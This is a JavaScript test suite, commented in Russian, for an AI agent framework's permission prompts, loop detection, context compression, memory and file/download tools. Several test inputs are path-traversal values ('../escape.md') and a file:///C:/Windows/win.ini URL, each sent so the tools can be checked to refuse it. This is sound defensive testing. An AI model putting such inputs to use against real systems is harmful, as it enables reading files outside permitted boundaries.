  const usageEvs = events.filter((e) => e.type === 'model_usage');
  assert.equal(usageEvs.length, 2, 'по событию model_usage на каждый вызов модели');
  assert.equal(usageEvs[0].metrics.calls, 1);
  assert.equal(usageEvs[0].metrics.completionTokens, 7);
  assert.equal(usageEvs[0].metrics.promptTokens, 20);
  assert.equal(usageEvs[0].metrics.contextTokens, 27);
  assert.equal(usageEvs[0].step, 1);
  assert.ok(names.indexOf('model_usage') < firstResult, 'метрики первого вызова — до вызова инструментов');
  assert.equal(usageEvs[1].metrics.calls, 2);
  assert.equal(usageEvs[1].metrics.completionTokens, 16);
  assert.equal(usageEvs[1].metrics.promptTokens, 30);
  assert.equal(usageEvs[1].metrics.contextTokens, 39);
  assert.equal(usageEvs[1].step, 2);
  assert.ok(doneEv.metrics.steps === 2 && Number.isFinite(doneEv.metrics.durationMs));
  // метрики сохраняются в финальном сообщении сессии (статистика видна после перезагрузки/в истории)
  const lastMsg = session.messages[session.messages.length - 1];
  assert.ok(lastMsg && lastMsg.metrics && lastMsg.metrics.calls === 2 && lastMsg.metrics.completionTokens === 16);
  assert.ok(Number.isFinite(lastMsg.metrics.durationMs));
  // токены записаны в статистику
  const sum = tokenStats.summary();
  assert.equal(sum.total.prompt, 50);
  assert.equal(sum.total.completion, 16);
  assert.equal(sum.total.requests, 2);
  assert.equal(tokenStats.session('sess-agent-1').requests, 2);
  await audit.flush();
  const logged = await audit.tail(20);
  assert.ok(logged.some((e) => e.tool === 'read_file' && e.ok === true));
  memory.close();
});

test('agent: подтверждение опасного действия (allow/deny) и понятная ошибка при отказе', async () => {
  const dir = tmp('agent2');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const permissions = new PermissionManager({ getSettings: () => settings });
  const audit = new AuditLog(dir);
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions, audit });
  await registry.init();
  const mkEngine = (responses) => ({ model: 'mock-model', contextLength: 100000, calls: [], async chat(opts) { this.calls.push(opts); return responses.shift(); } });
  const cmdCall = (id, command) => ({ content: '', reasoning: '', tool_calls: [{ id, type: 'function', function: { name: 'run_command', arguments: JSON.stringify({ command }) } }], finish_reason: 'tool_calls', timing: {} });

  // allow
  let confirmPayload = null;
  const engine1 = mkEngine([
    cmdCall('c1', 'echo allowed-run'),
    { content: 'Команда выполнена.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} },
  ]);
  const agent1 = new Agent({ engine: engine1, registry, memory: null });
  const session1 = { id: 'sess-allow', messages: [], workspace: dir };
  const out1 = await agent1.run({ session: session1, userMessage: 'выполни', onEvent: () => {}, confirm: async (p) => { confirmPayload = p; return { decision: 'allow' }; } });
  assert.equal(out1, 'Команда выполнена.');
  assert.equal(confirmPayload.tool, 'run_command');
  const toolMsg1 = engine1.calls[1].messages.find((m) => m.role === 'tool');
  assert.ok(String(toolMsg1.content).includes('allowed-run'));

  // deny
  const engine2 = mkEngine([
    cmdCall('c2', 'echo denied-run'),
    { content: 'Готово: действие отменено по решению пользователя.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} },
  ]);
  const agent2 = new Agent({ engine: engine2, registry, memory: null });
  const events2 = [];
  const session2 = { id: 'sess-deny', messages: [], workspace: dir };
  const out2 = await agent2.run({ session: session2, userMessage: 'выполни', onEvent: (e) => events2.push(e), confirm: async () => ({ decision: 'deny' }) });
  assert.equal(out2, 'Готово: действие отменено по решению пользователя.');
  const toolMsg2 = engine2.calls[1].messages.find((m) => m.role === 'tool');
  assert.match(String(toolMsg2.content), /ОТКАЗ ПОЛЬЗОВАТЕЛЯ/);
  const resEv = events2.find((e) => e.type === 'tool_result');
  assert.equal(resEv.ok, false);
  assert.equal(resEv.denied, true);
  await audit.flush();
  const entries = await audit.tail(20);
  assert.ok(entries.some((e) => e.tool === 'run_command' && e.decision === 'approved' && e.approval === 'allow'));
  assert.ok(entries.some((e) => e.tool === 'run_command' && e.decision === 'denied' && e.approval === 'deny'));
});

test('agent: изображение прикрепляется к tool-сообщению, а при отказе модели запрос повторяется без него', async () => {
  const dir = tmp('agent3');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  registry._register({
    name: 'fake_vision', description: 'тестовый инструмент с картинкой', parameters: { type: 'object', properties: {} },
    async execute() { return { __ferst_images: [{ mime: 'image/png', data: 'iVBORw0KGgo=', name: 'pic.png' }], text: 'картинка прикреплена' }; },
  }, { custom: true, lang: 'javascript' });

  let call = 0;
  const seen = [];
  const engine = {
    model: 'mock-vision', contextLength: 100000,
    async chat(opts) {
      call++;
      const msgs = JSON.parse(JSON.stringify(opts.messages));
      seen.push(msgs);
      if (call === 1) {
        return { content: '', reasoning: '', tool_calls: [{ id: 'v1', type: 'function', function: { name: 'fake_vision', arguments: '{}' } }], finish_reason: 'tool_calls', timing: {} };
      }
      if (call === 2) {
        // проверяем, что картинка реально пришла в сообщении инструмента
        const tm = msgs.find((m) => m.role === 'tool');
        assert.ok(Array.isArray(tm.content));
        assert.ok(tm.content.some((p) => p.type === 'image_url' && p.image_url.url.startsWith('data:image/png;base64,')));
        const err = new Error('Движок вернул HTTP 400: image input is not supported by this model');
        throw err;
      }
      // третий вызов — после retry без картинок
      const tm = msgs.find((m) => m.role === 'tool');
      assert.equal(typeof tm.content, 'string');
      assert.ok(tm.content.includes('изображение недоступно'));
      return { content: 'Модель без зрения: опираюсь на OCR.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const session = { id: 'sess-vision', messages: [], workspace: dir };
  const out = await agent.run({ session, userMessage: 'посмотри картинку', onEvent: (e) => events.push(e) });
  assert.equal(out, 'Модель без зрения: опираюсь на OCR.');
  assert.equal(call, 3, 'должен быть вызов инструмента, отказ модели с картинкой и повтор без неё');
  assert.ok(events.some((e) => e.type === 'note' && /без него|изображение/i.test(e.text)));
  // tool-сообщение с картинкой в архиве события tool_result не содержит base64 (только текст)
  const tr = events.find((e) => e.type === 'tool_result');
  assert.equal(tr.ok, true);
  assert.ok(!JSON.stringify(tr).includes('iVBORw0KGgo'));
});

test('tools: метаданные скриншотов возвращаются для превью в чате отдельно от результата', async () => {
  const dir = tmp('shots-reg');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  registry._register({
    name: 'fake_shot', description: 'тестовый скриншот', parameters: { type: 'object', properties: {} },
    async execute() {
      return {
        __ferst_images: [{ mime: 'image/png', data: 'iVBORw0KGgo=', name: 'screenshots/pc-1.png' }],
        __ferst_screenshots: [
          { path: 'screenshots\\pc-1.png', workspace: dir, title: 'Скриншот экрана — Тест', width: 800, height: 600, bytes: 2048, secret: 'не утекает' },
          { path: '', workspace: dir, title: 'пустой' },
          null,
        ],
        text: 'Скриншот сохранён: screenshots/pc-1.png',
      };
    },
  }, { custom: true, lang: 'javascript' });
  const out = await registry.execute('fake_shot', '{}');
  assert.equal(out.ok, true);
  assert.equal(out.result, 'Скриншот сохранён: screenshots/pc-1.png');
  assert.equal(out.images.length, 1);
  assert.deepEqual(out.screenshots, [{
    path: 'screenshots/pc-1.png', workspace: dir, title: 'Скриншот экрана — Тест', width: 800, height: 600, bytes: 2048,
  }]);
  assert.ok(!JSON.stringify(out.screenshots).includes('iVBOR'));
  // обычный объектный результат инструмента без служебных полей не подменяется на 'ok'
  registry._register({
    name: 'fake_obj', description: 'объектный результат', parameters: { type: 'object', properties: {} },
    async execute() { return { value: 42, nested: { ok: true } }; },
  }, { custom: true, lang: 'javascript' });
  const objOut = await registry.execute('fake_obj', '{}');
  assert.equal(objOut.ok, true);
  assert.match(objOut.result, /"value": 42/);
  assert.match(objOut.result, /"ok": true/);
});

test('agent: скриншот в tool_result сохраняется в истории и не встраивает base64 в tool-сообщение', async () => {
  const dir = tmp('shots-agent');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const shotMeta = { path: 'screenshots/pc-1.png', workspace: dir, title: 'Скриншот экрана', width: 1280, height: 720, bytes: 4096 };
  registry._register({
    name: 'fake_shot', description: 'тестовый скриншот', parameters: { type: 'object', properties: {} },
    async execute() {
      return { __ferst_screenshots: [shotMeta], text: 'Скриншот сохранён: screenshots/pc-1.png' };
    },
  }, { custom: true, lang: 'javascript' });
  let call = 0;
  const engine = {
    model: 'mock-shot', contextLength: 100000,
    async chat(opts) {
      call++;
      if (call === 1) {
        return { content: '', reasoning: '', tool_calls: [{ id: 'sh1', type: 'function', function: { name: 'fake_shot', arguments: '{}' } }], finish_reason: 'tool_calls', timing: {} };
      }
      const tm = opts.messages.find((m) => m.role === 'tool');
      assert.equal(typeof tm.content, 'string');
      assert.ok(tm.content.includes('screenshots/pc-1.png'));
      return { content: 'Скриншот готов.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const session = { id: 'sess-shots', messages: [], workspace: dir };
  const out = await agent.run({ session, userMessage: 'сделай скриншот', onEvent: (e) => events.push(e) });
  assert.equal(out, 'Скриншот готов.');
  const tr = events.find((e) => e.type === 'tool_result' && e.name === 'fake_shot');
  assert.ok(tr);
  assert.equal(tr.ok, true);
  assert.deepEqual(tr.screenshots, [shotMeta]);
  assert.ok(!JSON.stringify(tr).includes('__ferst_screenshots'));
  const assistant = session.messages.find((m) => m.role === 'assistant' && Array.isArray(m.toolCalls) && m.toolCalls.some((t) => t.name === 'fake_shot'));
  assert.ok(assistant);
  const entry = assistant.toolCalls.find((t) => t.name === 'fake_shot');
  assert.deepEqual(entry.screenshots, [shotMeta]);
});

test('agent: детектор зацикливания останавливает повторяющийся вызов', async () => {
  const dir = tmp('loop');
  fs.writeFileSync(path.join(dir, 'f.txt'), 'x', 'utf8');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  let calls = 0;
  const engine = {
    model: 'mock-loop', contextLength: 100000,
    async chat() {
      calls++;
      return {
        content: '', reasoning: '', finish_reason: 'tool_calls', timing: {},
        tool_calls: [{ id: 'same-' + calls, type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'f.txt' }) } }],
      };
    },
  };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const session = { id: 'sess-loop', messages: [], workspace: dir };
  const out = await agent.run({ session, userMessage: 'читай файл бесконечно', onEvent: (e) => events.push(e) });
  assert.equal(out, null, 'при зацикливании агент возвращает null');
  assert.ok(calls >= 8 && calls <= 9, 'должно быть остановлено около 8-го повтора, вызовов: ' + calls);
  const err = events.find((e) => e.type === 'error');
  assert.ok(err && /зациклился/.test(err.message));
  const lastTool = events.filter((e) => e.type === 'tool_result').pop();
  assert.equal(lastTool.ok, false);
  assert.match(lastTool.error, /зацикливание/);
});

test('agent: автопродолжение после ответа-анонса', async () => {
  const dir = tmp('cont');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const responses = [
    { content: 'Сейчас проверю файлы.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} },
    { content: 'Готово: всё в порядке.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} },
  ];
  const engineCalls = [];
  const engine = { model: 'mock-cont', contextLength: 100000, async chat(opts) { engineCalls.push(opts); return responses.shift(); } };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const session = { id: 'sess-cont', messages: [], workspace: dir };
  const out = await agent.run({ session, userMessage: 'проверь', onEvent: (e) => events.push(e) });
  assert.equal(engineCalls.length, 2, 'после анонса должен быть второй вызов модели');
  assert.ok(out.includes('Сейчас проверю файлы.') && out.includes('Готово: всё в порядке.'));
  assert.ok(events.some((e) => e.type === 'done'));
});

test('agent: сжатие контекста при заполнении окна (LLM-саммари, protocol-safe)', async () => {
  const dir = tmp('compress');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const memory = new Memory(dir, { getWorkspace: () => dir });
  await memory.init();
  const calls = [];
  const engine = {
    model: 'mock-compress', contextLength: 1200, // порог 80% ≈ 960 токенов — сжатие сработает на длинной истории
    async chat(opts) {
      calls.push(opts);
      if (!opts.tools) return { content: 'Краткое саммари ранней истории: обсуждали проект и файлы.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
      return { content: 'Готово: контекст сжат, продолжаю работу.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  const messages = [];
  for (let i = 0; i < 12; i++) {
    messages.push({ role: i % 2 === 0 ? 'user' : 'assistant', content: `Сообщение ${i}: ` + 'длинный текст обсуждения '.repeat(60), ts: Date.now() });
  }
  const session = { id: 'sess-compress', messages, workspace: dir };
  const agent = new Agent({ engine, registry, memory });
  const events = [];
  const out = await agent.run({ session, userMessage: 'продолжай', onEvent: (e) => events.push(e) });
  assert.equal(out, 'Готово: контекст сжат, продолжаю работу.');
  assert.ok(session.compression && session.compression.summary.includes('саммари'), 'саммари должно сохраниться в сессии');
  assert.equal(session.compression.coveredCount, 5, 'сжаты 5 самых старых сообщений (12 исходных + сообщение пользователя − 8 свежих)');
  const compEv = events.find((e) => e.type === 'compress');
  assert.ok(compEv && compEv.covered >= 4);
  assert.equal(calls.length, 2);
  assert.equal(calls[0].tools, null, 'первый вызов — суммаризатор без инструментов');
  assert.ok(Array.isArray(calls[1].tools) && calls[1].tools.length > 0, 'второй вызов — агент с инструментами');
  // саммари подставлено в системный промпт основного вызова
  assert.ok(String(calls[1].messages[0].content).includes('Краткое саммари ранней истории'));
  memory.close();
});

test('reflection: фоновый экстрактор сохраняет факты, саммари и заметки', async () => {
  const dir = tmp('reflect');
  const memory = new Memory(dir, { getWorkspace: () => dir });
  await memory.init();
  let calls = 0;
  const engine = {
    model: 'mock-reflect',
    async chat(opts) {
      calls++;
      assert.ok(Array.isArray(opts.messages));
      return {
        content: JSON.stringify({
          reflection: 'Пользователь поделился городом проживания.',
          summary: 'Пользователь сообщил, что живёт в Москве.',
          facts: [{ subject: 'Пользователь', attribute: 'город', value: 'Москва', tags: ['город'], confidence: 0.9 }],
          memories: [{ file: 'USER.md', title: 'Привычки', content: 'Кофе пьёт только без сахара, по утрам', tags: ['привычки'] }],
          project_notes: [],
        }),
        reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {},
      };
    },
  };
  const reflector = new Reflector({ root: dir, engine, memory, projectNotes: null });
  const session = {
    id: 'sess-reflect', title: 'О городе', workspace: dir,
    messages: [
      { role: 'user', content: 'Я живу в Москве', ts: Date.now() - 1000 },
      { role: 'assistant', content: 'Запомнил, спасибо!', ts: Date.now() },
    ],
  };
  const res = await reflector.reflect(session);
  assert.equal(calls, 1);
  assert.equal(res.error, null);
  assert.ok(res.savedFacts.length >= 1, 'факт должен сохраниться');
  const facts = memory.listFacts({ subject: 'Пользователь', limit: 10 });
  assert.ok(facts.some((f) => f.attribute === 'город' && f.value === 'Москва' && f.status === 'active'));
  assert.ok(res.summary && res.summary.id, 'саммари хода сохранено');
  const sums = memory.listSummaries({ level: 'turn', sessionId: 'sess-reflect', limit: 5 });
  assert.ok(sums.some((s) => String(s.content || '').includes('Москве')), 'саммари содержит суть хода');
  assert.ok(res.saved.length >= 1, 'заметка сохранена');
  assert.ok(fs.readFileSync(path.join(dir, 'data', 'memory', 'USER.md'), 'utf8').includes('Кофе пьёт только без сахара'));
  assert.ok(fs.existsSync(path.join(dir, 'data', 'reflections.json')));
  memory.close();
});

/* ---------------- Инструменты: multi_edit, файловые операции, документы, сеть, буфер, система, навыки ---------------- */

test('multi_edit: атомарные множественные правки, replace_all и откат одним снапшотом', async () => {
  const dir = tmp('multiedit');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const snapshots = new SnapshotStore(dir);
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }), snapshots });
  await registry.init();
  const session = { id: 's-me', workspace: dir };
  const file = path.join(dir, 'app.js');
  fs.writeFileSync(file, 'const a = 1;\nconst b = 2;\nconsole.log(a + b);\n', 'utf8');
  const r = await registry.execute('multi_edit', JSON.stringify({ path: 'app.js', edits: [
    { old_string: 'const a = 1;', new_string: 'const a = 10;' },
    { old_string: 'const b = 2;', new_string: 'const b = 20;' },
    { old_string: 'console.log(a + b);', new_string: 'console.log(a * b);' },
  ] }), { session, toolCallId: 'call-me1' });
  assert.equal(r.ok, true, r.error);
  assert.ok(r.snapshot && r.snapshot.batchId, 'один снапшот на весь пакет');
  assert.equal(fs.readFileSync(file, 'utf8'), 'const a = 10;\nconst b = 20;\nconsole.log(a * b);\n');
  assert.match(r.result, /Применено правок: 3/);
  const rr = await snapshots.restore(r.snapshot.batchId, { sessionId: session.id });
  assert.equal(rr.ok, true);
  assert.equal(fs.readFileSync(file, 'utf8'), 'const a = 1;\nconst b = 2;\nconsole.log(a + b);\n');

  // атомарность: вторая правка ошибочна → файл не изменился
  const bad = await registry.execute('multi_edit', JSON.stringify({ path: 'app.js', edits: [
    { old_string: 'const a = 1;', new_string: 'const a = 99;' },
    { old_string: 'нет такого текста', new_string: 'x' },
  ] }), { session });
  assert.equal(bad.ok, false);
  assert.match(bad.error, /Правка #2/);
  assert.equal(fs.readFileSync(file, 'utf8'), 'const a = 1;\nconst b = 2;\nconsole.log(a + b);\n');

  // неоднозначная old_string без replace_all — ошибка; с replace_all — замена всех
  fs.writeFileSync(path.join(dir, 'dup.txt'), 'x\nx\n', 'utf8');
  const dup = await registry.execute('multi_edit', JSON.stringify({ path: 'dup.txt', edits: [{ old_string: 'x', new_string: 'y' }] }), { session });
  assert.equal(dup.ok, false);
  assert.match(dup.error, /2 совпадений/);
  assert.equal(fs.readFileSync(path.join(dir, 'dup.txt'), 'utf8'), 'x\nx\n');
  const ra = await registry.execute('multi_edit', JSON.stringify({ path: 'dup.txt', edits: [{ old_string: 'x', new_string: 'y', replace_all: true }] }), { session });
  assert.equal(ra.ok, true, ra.error);
  assert.equal(fs.readFileSync(path.join(dir, 'dup.txt'), 'utf8'), 'y\ny\n');
});

test('fileops: find_files, make_dir, copy_file, move_file, delete_file (подтверждение + откат)', async () => {
  const dir = tmp('fileops');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const audit = new AuditLog(dir);
  const snapshots = new SnapshotStore(dir);
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }), audit, snapshots });
  await registry.init();
  const session = { id: 's-fops', workspace: dir };
  fs.mkdirSync(path.join(dir, 'src', 'sub'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'readme.md'), '# readme', 'utf8');
  fs.writeFileSync(path.join(dir, 'src', 'a.js'), 'a', 'utf8');
  fs.writeFileSync(path.join(dir, 'src', 'sub', 'b.js'), 'b', 'utf8');
  fs.writeFileSync(path.join(dir, 'notes.txt'), 'n', 'utf8');

  const f1 = await registry.execute('find_files', JSON.stringify({ pattern: '*.js' }), { session });
  assert.equal(f1.ok, true, f1.error);
  assert.match(f1.result, /src\/a\.js/);
  assert.match(f1.result, /src\/sub\/b\.js/);
  assert.ok(!f1.result.includes('notes.txt'));
  const f2 = await registry.execute('find_files', JSON.stringify({ pattern: 'src/**/*.js' }), { session });
  assert.equal(f2.ok, true, f2.error);
  assert.match(f2.result, /src\/sub\/b\.js/);
  const f3 = await registry.execute('find_files', JSON.stringify({ pattern: '*.zzz' }), { session });
  assert.equal(f3.ok, true);
  assert.match(f3.result, /не найдены/i);

  const md = await registry.execute('make_dir', JSON.stringify({ path: 'out/inner' }), { session });
  assert.equal(md.ok, true, md.error);
  assert.ok(fs.existsSync(path.join(dir, 'out', 'inner')));

  const cp = await registry.execute('copy_file', JSON.stringify({ source: 'readme.md', destination: 'out/readme-copy.md' }), { session });
  assert.equal(cp.ok, true, cp.error);
  assert.equal(fs.readFileSync(path.join(dir, 'out', 'readme-copy.md'), 'utf8'), '# readme');
  const cpNoOverwrite = await registry.execute('copy_file', JSON.stringify({ source: 'notes.txt', destination: 'out/readme-copy.md' }), { session });
  assert.equal(cpNoOverwrite.ok, false);
  assert.match(cpNoOverwrite.error, /уже существует/);

  const mv = await registry.execute('move_file', JSON.stringify({ source: 'notes.txt', destination: 'out/notes-moved.txt' }), { session });
  assert.equal(mv.ok, true, mv.error);
  assert.ok(!fs.existsSync(path.join(dir, 'notes.txt')));
  assert.ok(fs.existsSync(path.join(dir, 'out', 'notes-moved.txt')));

  const bad = await registry.execute('copy_file', JSON.stringify({ source: 'readme.md', destination: '../escape.md' }), { session });
  assert.equal(bad.ok, false);
  assert.match(bad.error, /вне рабочей папки/);

  // delete_file: без пользователя (как cron) — запрещено; с подтверждением — удалено, снапшот откатывает
  const prevNoRecycle = process.env.FERST_NO_RECYCLE;
  process.env.FERST_NO_RECYCLE = '1';
  try {
    const target = path.join(dir, 'out', 'readme-copy.md');
    const d0 = await registry.execute('delete_file', JSON.stringify({ path: 'out/readme-copy.md' }), { session });
    assert.equal(d0.ok, false);
    assert.equal(d0.denied, true);
    assert.ok(fs.existsSync(target));
    let asked = null;
    const d1 = await registry.execute('delete_file', JSON.stringify({ path: 'out/readme-copy.md' }), { session, toolCallId: 'call-del1', confirm: async (p) => { asked = p; return { decision: 'allow' }; } });
    assert.equal(d1.ok, true, d1.error);
    assert.equal(asked.tool, 'delete_file');
    assert.ok(!fs.existsSync(target));
    assert.ok(d1.snapshot && d1.snapshot.batchId, 'снапшот удаляемого файла');
    const rest = await snapshots.restore(d1.snapshot.batchId, { sessionId: session.id });
    assert.equal(rest.ok, true);
    assert.equal(fs.readFileSync(target, 'utf8'), '# readme');
    const dDir = await registry.execute('delete_file', JSON.stringify({ path: 'out' }), { session, confirm: async () => ({ decision: 'allow' }) });
    assert.equal(dDir.ok, false);
    assert.match(dDir.error, /recursive/);
  } finally {
    if (prevNoRecycle === undefined) delete process.env.FERST_NO_RECYCLE; else process.env.FERST_NO_RECYCLE = prevNoRecycle;
  }
});

test('read_document: извлечение текста из HTML, DOCX, CSV и чтение порциями', async () => {
  const dir = tmp('readdoc');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const session = { id: 's-doc', workspace: dir };
  fs.writeFileSync(path.join(dir, 'page.html'), '<html><head><style>p{color:red}</style></head><body><h1>Заголовок</h1><p>Привет мир</p></body></html>', 'utf8');
  const h = await registry.execute('read_document', JSON.stringify({ path: 'page.html' }), { session });
  assert.equal(h.ok, true, h.error);
  assert.match(h.result, /Заголовок/);
  assert.match(h.result, /Привет мир/);
  assert.ok(!h.result.includes('color:red'), 'стили не должны попадать в текст');

  // DOCX (минимальный валидный zip с word/document.xml — формат ZIP STORE поддерживается)
  const xml = '<w:document><w:body><w:p><w:r><w:t>Привет из DOCX</w:t></w:r></w:p></w:body></w:document>';
  fs.writeFileSync(path.join(dir, 'doc.docx'), backupLib.buildZip([{ name: 'word/document.xml', data: Buffer.from(xml, 'utf8') }]));
  const d = await registry.execute('read_document', JSON.stringify({ path: 'doc.docx' }), { session });
  assert.equal(d.ok, true, d.error);
  assert.match(d.result, /Привет из DOCX/);
  assert.match(d.result, /DOCX/);

  // CSV + порции
  const csv = 'имя,возраст\n' + Array.from({ length: 50 }, (_, i) => `Строка${i},${i}`).join('\n');
  fs.writeFileSync(path.join(dir, 'data.csv'), csv, 'utf8');
  const part1 = await registry.execute('read_document', JSON.stringify({ path: 'data.csv', limit: 500 }), { session });
  assert.equal(part1.ok, true, part1.error);
  assert.match(part1.result, /есть продолжение: вызови read_document с offset=500/);
  const part2 = await registry.execute('read_document', JSON.stringify({ path: 'data.csv', offset: 500, limit: 500 }), { session });
  assert.equal(part2.ok, true, part2.error);
  assert.match(part2.result, /Строка/);

  const missing = await registry.execute('read_document', JSON.stringify({ path: 'нет.pdf' }), { session });
  assert.equal(missing.ok, false);
  const outside = await registry.execute('read_document', JSON.stringify({ path: '../x.pdf' }), { session });
  assert.equal(outside.ok, false);
  fs.writeFileSync(path.join(dir, 'blob.zzz'), 'x');
  const unsupported = await registry.execute('read_document', JSON.stringify({ path: 'blob.zzz' }), { session });
  assert.equal(unsupported.ok, false);
  assert.match(unsupported.error, /не поддерживается/i);
});

test('download_file: скачивание в рабочую папку, лимиты, overwrite и запрет не-http', async () => {
  const http = require('http');
  const dir = tmp('download');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const session = { id: 's-dl', workspace: dir };
  const payload = Buffer.from('Скачанный текст INFINITY-AGENT', 'utf8');
  const big = Buffer.alloc(300 * 1024, 65);
  const srv = http.createServer((req, res) => {
    if (req.url === '/file.txt') { res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8', 'Content-Length': payload.length }); res.end(payload); return; }
    if (req.url === '/big.bin') { res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Length': big.length }); res.end(big); return; }
    res.writeHead(404); res.end('not found');
  });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  const port = srv.address().port;
  try {
    const r1 = await registry.execute('download_file', JSON.stringify({ url: `http://127.0.0.1:${port}/file.txt`, path: 'docs/file.txt' }), { session });
    assert.equal(r1.ok, true, r1.error);
    assert.equal(fs.readFileSync(path.join(dir, 'docs', 'file.txt'), 'utf8'), payload.toString('utf8'));
    assert.match(r1.result, /docs\/file\.txt/);
    // без path — в downloads/<имя из URL>
    const r2 = await registry.execute('download_file', JSON.stringify({ url: `http://127.0.0.1:${port}/file.txt` }), { session });
    assert.equal(r2.ok, true, r2.error);
    assert.ok(fs.existsSync(path.join(dir, 'downloads', 'file.txt')));
    // существующий файл без overwrite — ошибка; с overwrite — перезапись
    const r3 = await registry.execute('download_file', JSON.stringify({ url: `http://127.0.0.1:${port}/file.txt`, path: 'docs/file.txt' }), { session });
    assert.equal(r3.ok, false);
    assert.match(r3.error, /уже существует/);
    fs.writeFileSync(path.join(dir, 'docs', 'file.txt'), 'старое', 'utf8');
    const r4 = await registry.execute('download_file', JSON.stringify({ url: `http://127.0.0.1:${port}/file.txt`, path: 'docs/file.txt', overwrite: true }), { session });
    assert.equal(r4.ok, true, r4.error);
    assert.equal(fs.readFileSync(path.join(dir, 'docs', 'file.txt'), 'utf8'), payload.toString('utf8'));
    // лимит размера (content-length)
    const r5 = await registry.execute('download_file', JSON.stringify({ url: `http://127.0.0.1:${port}/big.bin`, max_size_mb: 0.1 }), { session });
    assert.equal(r5.ok, false);
    assert.match(r5.error, /слишком большой|лимит/i);
    // 404
    const r6 = await registry.execute('download_file', JSON.stringify({ url: `http://127.0.0.1:${port}/nope` }), { session });
    assert.equal(r6.ok, false);
    assert.match(r6.error, /404/);
    // только http/https и путь внутри рабочей папки
    const r7 = await registry.execute('download_file', JSON.stringify({ url: 'file:///C:/Windows/win.ini' }), { session });
    assert.equal(r7.ok, false);
    const r8 = await registry.execute('download_file', JSON.stringify({ url: `http://127.0.0.1:${port}/file.txt`, path: '../escape.txt' }), { session });
    assert.equal(r8.ok, false);
  } finally {
    srv.close();
  }
});

test('skills: list_skills, read_skill, delete_skill (с подтверждением)', async () => {
  const dir = tmp('skills');
  fs.mkdirSync(path.join(dir, 'skills'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'skills', 'alpha.md'), '---\nname: alpha\ndescription: Первый навык\nkeywords: один, два\n---\n\n# Alpha\n\nТело навыка alpha.\n', 'utf8');
  fs.writeFileSync(path.join(dir, 'skills', 'beta.md'), '---\nname: beta\ndescription: Второй навык\nkeywords: три\n---\n\n# Beta\n\nТело навыка beta.\n', 'utf8');
  const skillStore = new SkillStore(dir);
  await skillStore.init();
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, skillStore, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const session = { id: 's-skills', workspace: dir };

  const list = await registry.execute('list_skills', '{}', { session });
  assert.equal(list.ok, true, list.error);
  assert.match(list.result, /alpha/);
  assert.match(list.result, /Первый навык/);
  assert.match(list.result, /beta/);

  const read = await registry.execute('read_skill', JSON.stringify({ name: 'alpha' }), { session });
  assert.equal(read.ok, true, read.error);
  assert.match(read.result, /Тело навыка alpha/);
  const readMissing = await registry.execute('read_skill', JSON.stringify({ name: 'nope' }), { session });
  assert.equal(readMissing.ok, false);
  assert.match(readMissing.error, /не найден/);

  // delete_skill — рискованный: без пользователя запрещено
  const delDenied = await registry.execute('delete_skill', JSON.stringify({ name: 'beta' }), { session });
  assert.equal(delDenied.ok, false);
  assert.equal(delDenied.denied, true);
  assert.ok(fs.existsSync(path.join(dir, 'skills', 'beta.md')));
  // с подтверждением — удаляет и переиндексирует
